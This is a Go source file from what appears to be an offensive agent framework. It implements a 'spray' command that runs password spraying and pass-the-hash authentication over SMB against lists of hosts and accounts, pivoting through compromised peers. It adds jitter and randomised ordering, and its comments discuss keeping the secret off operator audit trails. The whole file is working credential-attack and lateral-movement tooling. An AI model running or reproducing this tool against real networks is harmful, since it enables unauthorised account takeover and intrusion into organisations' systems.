package reconcmd

import (
	"context"
	"encoding/json"
	"fmt"
	"strconv"
	"strings"
	"time"

	"internal/sync-mesh/pkg/lateral"
	"internal/sync-mesh/pkg/recon"
)

// SprayCommand runs a lockout-aware password spray from the peer over SMB
// (NTLMv2, pass-the-hash supported). The password-spray path of the Recon &
// Enumeration Blueprint v9.
//
// It sprays ONE secret across MANY accounts with randomized order and
// crypto/rand jitter, and aborts as soon as lockouts appear — the safety logic
// lives in the unit-tested engine (pkg/recon.Spray). The secret rides the
// encrypted mesh in the command args and is never echoed back in the report;
// use the controller's -env form so it stays off the operator's argv/audit.
//
// Rest-gaps (honest): SMB backend only (LDAP/WinRM are recorded in the report's
// protocol field for a future backend); the lockout THRESHOLD is not
// pre-verified — the SAMR password-policy read is a rest-gap — so the guard is
// reactive (abort-on-lockout), not preventive. Spraying is high-detection
// (Windows Security 4625, DC 4771/4776); pair with detection/sigma.
type SprayCommand struct {
	via *Via // may be nil; only required for --via
}

func NewSprayCommand(v *Via) *SprayCommand { return &SprayCommand{via: v} }

func (c *SprayCommand) Name() string { return "spray" }
func (c *SprayCommand) Description() string {
	return "lockout-aware password spray over SMB (randomized order, jitter, abort-on-lockout; NTLMv2 + PtH)"
}

// Execute parses "<targets> <users> <secret> [flags]" where <targets> and
// <users> are comma-separated lists and <secret> is a password, LM:NT/NT hash,
// or "-" for an empty/null spray.
func (c *SprayCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	toks := strings.Fields(rawArgs)
	if len(toks) < 3 {
		return "", fmt.Errorf("usage: spray <host,host,...> <user,user,...> <pass|nthash|-> " +
			"[--domain D] [--port 445] [--protocol smb] [--jitter-min 500] [--jitter-max 2000] " +
			"[--lockout-safe] [--max-lockouts N] [--dry-run] [--via PEER[,PEER...]]")
	}

	targets := recon.SplitList(toks[0])
	users := recon.SplitList(toks[1])
	if len(targets) == 0 {
		return "", fmt.Errorf("no targets parsed from %q", toks[0])
	}
	if len(users) == 0 {
		return "", fmt.Errorf("no users parsed from %q", toks[1])
	}
	pass, hash := lateral.ParseSMBSecret(toks[2])

	cfg := recon.SprayConfig{
		Targets:  targets,
		Users:    users,
		Protocol: "smb",
		Jitter:   recon.Jitter{Min: 500 * time.Millisecond, Max: 2000 * time.Millisecond},
	}

	port := 445
	var viaCSV string
	rest := toks[3:]
	for i := 0; i < len(rest); i++ {
		flag := rest[i]
		next := func() (string, error) {
			if i+1 >= len(rest) {
				return "", fmt.Errorf("%s needs a value", flag)
			}
			i++
			return rest[i], nil
		}
		var err error
		var v string
		switch flag {
		case "--domain":
			if v, err = next(); err == nil {
				cfg.Domain = v
			}
		case "--port":
			if v, err = next(); err == nil {
				if port, err = strconv.Atoi(v); err != nil {
					err = fmt.Errorf("invalid --port %q", v)
				}
			}
		case "--protocol":
			if v, err = next(); err == nil {
				if !strings.EqualFold(v, "smb") {
					return "", fmt.Errorf("protocol %q not supported (SMB only; LDAP/WinRM are a documented rest-gap)", v)
				}
			}
		case "--jitter-min":
			if v, err = next(); err == nil {
				var ms int
				if ms, err = strconv.Atoi(v); err != nil {
					err = fmt.Errorf("invalid --jitter-min %q", v)
				} else {
					cfg.Jitter.Min = time.Duration(ms) * time.Millisecond
				}
			}
		case "--jitter-max":
			if v, err = next(); err == nil {
				var ms int
				if ms, err = strconv.Atoi(v); err != nil {
					err = fmt.Errorf("invalid --jitter-max %q", v)
				} else {
					cfg.Jitter.Max = time.Duration(ms) * time.Millisecond
				}
			}
		case "--max-lockouts":
			if v, err = next(); err == nil {
				if cfg.MaxLockouts, err = strconv.Atoi(v); err != nil {
					err = fmt.Errorf("invalid --max-lockouts %q", v)
				}
			}
		case "--lockout-safe":
			cfg.LockoutSafe = true
		case "--dry-run":
			cfg.DryRun = true
		case "--via":
			if v, err = next(); err == nil {
				viaCSV = v
			}
		default:
			return "", fmt.Errorf("unknown flag %q", flag)
		}
		if err != nil {
			return "", err
		}
	}

	hops, err := c.via.hops(viaCSV)
	if err != nil {
		return "", err
	}
	dialer := c.via.smbDialer(hops)

	// Bound the whole spray so a hung target set cannot wedge the agent.
	ctx, cancel := context.WithTimeout(ctx, 10*time.Minute)
	defer cancel()

	// SMB auth backend: build per-user creds, probe, classify the NT status.
	// The secret is captured here and never passed through the report.
	var auth recon.AuthFunc
	if !cfg.DryRun {
		auth = func(ctx context.Context, host, user, _ string) (recon.Outcome, error) {
			h, p := lateral.SplitHostPort(host, port)
			creds := lateral.SMBCreds{User: user, Password: pass, Hash: hash, Domain: cfg.Domain, Dialer: dialer}
			status, err := lateral.SMBAuth(ctx, h, p, creds)
			if err != nil && status == 0 {
				return recon.OutcomeError, err // transport-level failure, no NT status
			}
			return recon.ClassifyNTStatus(status), err
		}
	}

	report, err := recon.Spray(ctx, cfg, auth)
	if err != nil {
		return "", err
	}
	out, _ := json.Marshal(report)
	return string(out), nil
}
